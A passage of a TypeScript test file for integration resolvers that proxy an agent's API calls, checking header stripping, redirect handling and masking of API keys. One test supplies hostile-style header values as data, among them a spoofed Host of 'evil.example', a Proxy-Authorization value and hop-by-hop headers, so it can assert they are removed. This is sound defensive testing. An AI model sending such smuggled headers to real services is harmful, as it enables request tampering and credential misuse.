      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const announced = async (root: BundlePackage) => {
      const resolver = new RemoteAppstrateIntegrationResolver({
        instance: "https://app.appstrate.com",
        apiKey: "ask_test",
        spaceId: "spc_1",
      });
      const [tool] = await resolver.resolve(
        [{ name: "@acme/api", version: "^1" }],
        makeBundle(root, [integ]),
      );
      const { properties } = tool!.parameters as { properties: { method: { enum: string[] } } };
      return { description: tool!.description, methods: properties.method.enum };
    };

    const agent = makePackage("@acme/agent", "1.0.0", "agent", {});
    const limited = {
      ...agent,
      manifest: {
        ...(agent.manifest as Record<string, unknown>),
        integrations_configuration: {
          "@acme/api": { _meta: { "dev.appstrate/api": { methods: ["GET"] } } },
        },
      },
    };
    const tool = await announced(limited);
    expect(tool.description).toEndWith("This agent's api_call allows GET only.");
    expect(tool.methods).toEqual(["GET"]);

    const open = await announced(agent);
    expect(open.description).not.toContain("This agent's api_call");
    expect(open.methods.length).toBeGreaterThan(1);
  });

  async function remoteTool(fetchImpl: typeof fetch): Promise<Tool> {
    const root = makePackage("@acme/agent", "1.0.0", "agent", {});
    const integ = makePackage(
      "@acme/api",
      "1.0.0",
      "integration",
      {},
      apiKeyIntegrationManifest("@acme/api").integration,
    );
    const resolver = new RemoteAppstrateIntegrationResolver({
      instance: "https://app.appstrate.com",
      apiKey: "ask_test",
      spaceId: "spc_1",
      fetch: fetchImpl,
    });
    const tools = await resolver.resolve(
      [{ name: "@acme/api", version: "^1" }],
      makeBundle(root, [integ]),
    );
    return tools[0]!;
  }

  it("applies the caller-header rule of fetchApiCall to the agent's headers", async () => {
    const calls: RequestInit[] = [];
    const tool = await remoteTool(((_url: string, init: RequestInit) => {
      calls.push(init);
      return Promise.resolve(new Response("{}", { status: 200 }));
    }) as typeof fetch);
    const { ctx } = makeCtx();
    await tool.execute(
      {
        method: "POST",
        target: "https://api.acme.com/v1/me",
        headers: {
          Host: "evil.example",
          Connection: "x-foo",
          "X-Foo": "bar",
          "Transfer-Encoding": "chunked",
          Upgrade: "websocket",
          "Proxy-Authorization": "Basic Zm9vOmJhcg==",
          "Content-Length": "3",
          "X-Max-Response-Size": "999999999",
          "X-Stream-Request": "1",
          "X-Custom": "kept",
        },
        body: "hello world",
      },
      ctx,
    );
    const h = new Headers(calls[0]!.headers);
    for (const name of [
      "host",
      "connection",
      "x-foo",
      "transfer-encoding",
      "upgrade",
      "proxy-authorization",
      "content-length",
      "x-max-response-size",
      "x-stream-request",
    ]) {
      expect(h.has(name)).toBe(false);
    }
    expect(h.get("X-Custom")).toBe("kept");
    expect(h.get("Authorization")).toBe("Bearer ask_test");
  });

  it("raises RESOLVER_HEADER_INVALID, unsent, on an agent header that is no HTTP field value", async () => {
    let calls = 0;
    const tool = await remoteTool((() => {
      calls += 1;
      return Promise.resolve(new Response("{}", { status: 200 }));
    }) as unknown as typeof fetch);
    const { ctx } = makeCtx();
    const call = tool.execute(
      { method: "GET", target: "https://api.acme.com/v1/me", headers: { "X-Custom": "a\u0001b" } },
      ctx,
    );
    await expect(call).rejects.toMatchObject({ code: "RESOLVER_HEADER_INVALID" });
    expect(calls).toBe(0);
  });

  it("sends a streamed file with its real Content-Length, never the agent's", async () => {
    const workspace = await realpath(await mkdtemp(join(tmpdir(), "afps-remote-stream-")));
    const size = STREAMING_THRESHOLD + 4096;
    await writeFile(join(workspace, "upload.bin"), new Uint8Array(size));
    const received: { contentLength: string | null; bytes: number }[] = [];
    const server = Bun.serve({
      port: 0,
      async fetch(request) {
        const bytes = (await request.arrayBuffer()).byteLength;
        received.push({ contentLength: request.headers.get("content-length"), bytes });
        return new Response("{}", { status: 200 });
      },
    });
    try {
      const tool = await remoteTool(((_url: string, init: RequestInit) =>
        fetch(`http://127.0.0.1:${server.port}/api/credential-proxy/proxy`, init)) as typeof fetch);
      const { ctx } = makeCtx();
      await tool.execute(
        {
          method: "POST",
          target: "https://api.acme.com/v1/upload",
          headers: { "Content-Length": "5" },
          body: { fromFile: "upload.bin" },
        },
        { ...ctx, workspace },
      );
      expect(received).toEqual([{ contentLength: String(size), bytes: size }]);
    } finally {
      server.stop(true);
      await rm(workspace, { recursive: true, force: true });
    }
  });

  it("sends a .json file body to the platform as JSON, buffered or streamed", async () => {
    const workspace = await realpath(await mkdtemp(join(tmpdir(), "afps-remote-json-")));
    const sent: { contentType: string | null; streamed: boolean }[] = [];
    const tool = await remoteTool(((_url: string, init: RequestInit) => {
      const headers = new Headers(init.headers);
      sent.push({
        contentType: headers.get("content-type"),
        streamed: headers.has("x-stream-request"),
      });
      return Promise.resolve(new Response("{}", { status: 200 }));
    }) as typeof fetch);
    try {
      await writeFile(join(workspace, "small.json"), '{"a":1}');
      await writeFile(
        join(workspace, "large.json"),
        JSON.stringify({ a: "x".repeat(STREAMING_THRESHOLD) }),
      );
      const ctx = { ...makeCtx().ctx, workspace };
      const call = { method: "POST", target: "https://api.acme.com/v1/records" };
      await tool.execute({ ...call, body: { fromFile: "small.json" } }, ctx);
      await tool.execute({ ...call, body: { fromFile: "large.json" } }, ctx);
      expect(sent).toEqual([
        { contentType: "application/json", streamed: false },
        { contentType: "application/json", streamed: true },
      ]);
    } finally {
      await rm(workspace, { recursive: true, force: true });
    }
  });

  it("returns the proxy's relayed 3xx as is, never following it (#2154)", async () => {
    const offList: string[] = [];
    const blob = Bun.serve({
      port: 0,
      fetch(request) {
        offList.push(request.url);
        return new Response("blob", { status: 200 });
      },
    });
    const proxyHits: string[] = [];
    const location = `http://127.0.0.1:${blob.port}/logs?sig=abc`;
    const proxy = Bun.serve({
      port: 0,
      fetch(request) {
        proxyHits.push(new URL(request.url).pathname);
        // The route relays an upstream redirect off authorized_uris unfollowed.
        return new Response(null, { status: 302, headers: { location } });
      },
    });
    try {
      const tool = await remoteTool(((_url: string, init: RequestInit) =>
        fetch(`http://127.0.0.1:${proxy.port}/api/credential-proxy/proxy`, init)) as typeof fetch);
      const { ctx } = makeCtx();
      const res = await tool.execute(
        { method: "GET", target: "https://api.github.com/repos/o/r/actions/jobs/1/logs" },
        ctx,
      );
      const body = JSON.parse((res.content[0] as { text: string }).text) as { status: number };
      expect(body.status).toBe(302);
      expect(JSON.stringify(res)).toContain(location);
      // One request, to the platform route only — nothing reached the redirect target.
      expect(proxyHits).toEqual(["/api/credential-proxy/proxy"]);
      expect(offList).toEqual([]);
    } finally {
      proxy.stop(true);
      blob.stop(true);
    }
  });
});

describe("LocalIntegrationResolver — a key delivered in the query", () => {
  const KEY = "l0cal/k+y";
  const SENT = "key=l0cal%2Fk%2By";

  async function localTool(
    opts: {
      authorizedUris?: string[];
      allowServerOverride?: boolean;
      key?: string;
      type?: string;
      placement?: string;
      injection?: { headerName: string };
    } = {},
    answers: Array<Response | Error> = [],
  ) {
    const { integration } = apiKeyIntegrationManifest("@acme/api", opts);
    if (opts.type) Object.assign(integration.auths.main, { type: opts.type });
    const { value } = integration.auths.main.delivery.http;
    Object.assign(integration.auths.main.delivery, {
      http: {
        in: opts.placement ?? "query",
        name: "key",
        value,
        ...(opts.allowServerOverride ? { allow_server_override: true } : {}),
      },
    });
    const sent: Array<{ url: string; headers: Headers }> = [];
    const resolver = new LocalIntegrationResolver({
      resolveHost: async () => ["203.0.113.7"],
      creds: {
        version: 1,
        integrations: {
          "@acme/api": {
            fields: { api_key: opts.key ?? KEY },
            ...(opts.injection ? { injection: opts.injection } : {}),
          },
        },
      },
      fetch: (async (url: string, init?: RequestInit) => {
        const answer = answers[sent.push({ url, headers: new Headers(init?.headers) }) - 1];
        if (answer instanceof Error) throw answer;
        return answer ?? new Response("{}");
      }) as unknown as typeof fetch,
    });
    const bundle = makeBundle(makePackage("@acme/agent", "1.0.0", "agent", {}), [
      makePackage("@acme/api", "1.0.0", "integration", {}, integration),
    ]);
    const [tool] = await resolver.resolve([{ name: "@acme/api", version: "^1" }], bundle);
    return {
      sent,
      call: (target: string, headers?: Record<string, string>) =>
        tool!.execute({ method: "GET", target, ...(headers ? { headers } : {}) }, makeCtx().ctx),
    };
  }

  it.each([
    ["oauth2", "query", "RFC 9700"],
    ["basic", "query", "RFC 7617"],
    ["api_key", "cookie", 'name: "Cookie"'],
    ["api_key", "path", "delivery.env"],
    ["mtls", "header", "not accepted on an auth of type mtls"],
  ])(
    "refuses a bundle whose %s auth delivers in: %s, before any call",
    async (type, placement, why) => {
      const refusal = await localTool({ type, placement }).then(
        () => null,
        (e: unknown) => (e as Error).message,
      );
      expect(refusal).toStartWith(
        `LocalIntegrationResolver: @acme/api, auth "main": delivery.http.in `,
      );
      expect(refusal).toContain(why);
    },
  );

  it("lets the creds file's own header injection stand in for a refused placement", async () => {
    const { call, sent } = await localTool({
      type: "oauth2",
      injection: { headerName: "Authorization" },
    });
    await call("https://api.acme.com/v1");
    expect(sent.map((s) => s.url)).toEqual(["https://api.acme.com/v1"]);
    expect(sent[0]!.headers.get("authorization")).toBe(KEY);
  });

  it.each(["header", "query"])(
    "gives the status the service sent, even one no `Response` can be built with, the key in the %s",
    async (placement) => {
      const answer = Object.defineProperty(new Response("no"), "status", { value: 999 });
      const { call } = await localTool({ placement }, [answer]);
      const { content, isError } = await call("https://api.acme.com/v1");
      expect(isError).toBe(true);
      expect(content).toMatchObject([{ text: expect.stringContaining('"status":999') }]);
    },
  );

  it("calls an exact authorized_uris entry, the key on the wire and in no header", async () => {
    const url = "https://api.acme.com/v1/items";
    const { call, sent } = await localTool({ authorizedUris: [url] });
    await call(url, { key: "kept", Authorization: "Bearer mine" });
    expect(sent.map((s) => s.url)).toEqual([`${url}?${SENT}`]);
    expect(sent[0]!.headers.get("key")).toBe("kept");
    expect(sent[0]!.headers.get("authorization")).toBeNull();
    expect(JSON.stringify([...sent[0]!.headers])).not.toContain("l0cal");
  });

  it("replaces the caller's own parameter, unless allow_server_override lets it win", async () => {
    const target = "https://api.acme.com/v1?key=mine&KEY=2&q=a+b";
    const strict = await localTool();
    await strict.call(target);
    expect(strict.sent[0]!.url).toBe(`https://api.acme.com/v1?KEY=2&q=a+b&${SENT}`);
    const open = await localTool({ allowServerOverride: true });
    await open.call(target);
    expect(open.sent[0]!.url).toBe(target);
  });

  it("hands the agent an off-allowlist redirect with the key masked", async () => {
    const { call, sent } = await localTool({}, [
      new Response(null, {
        status: 302,
        headers: { location: `https://files.other.net/x?${SENT}&sig=1` },
      }),
    ]);
    const result = JSON.stringify(await call("https://api.acme.com/v1"));
    expect(sent).toHaveLength(1);
    expect(result).toContain("https://files.other.net/x?key=REDACTED&sig=1");
    expect(result).not.toContain("l0cal");
  });

  it("throws a transport error that holds the key nowhere", async () => {
    const url = `https://api.acme.com/v1?${SENT}`;
    const { call } = await localTool({}, [
      Object.assign(new Error(`cannot reach ${url}`), { code: "ECONNRESET", path: url }),
    ]);
    const err = await call("https://api.acme.com/v1").then(
      () => null,
      (e: unknown) => e as Error & { details: unknown },
    );
    expect(err).toMatchObject({ code: "upstream_unreachable" });
    const own = Object.getOwnPropertyNames(err).map((k) => (err as never)[k]);
    expect(`${JSON.stringify(own)} ${Bun.inspect(err)}`).not.toContain("l0cal");
  });
});
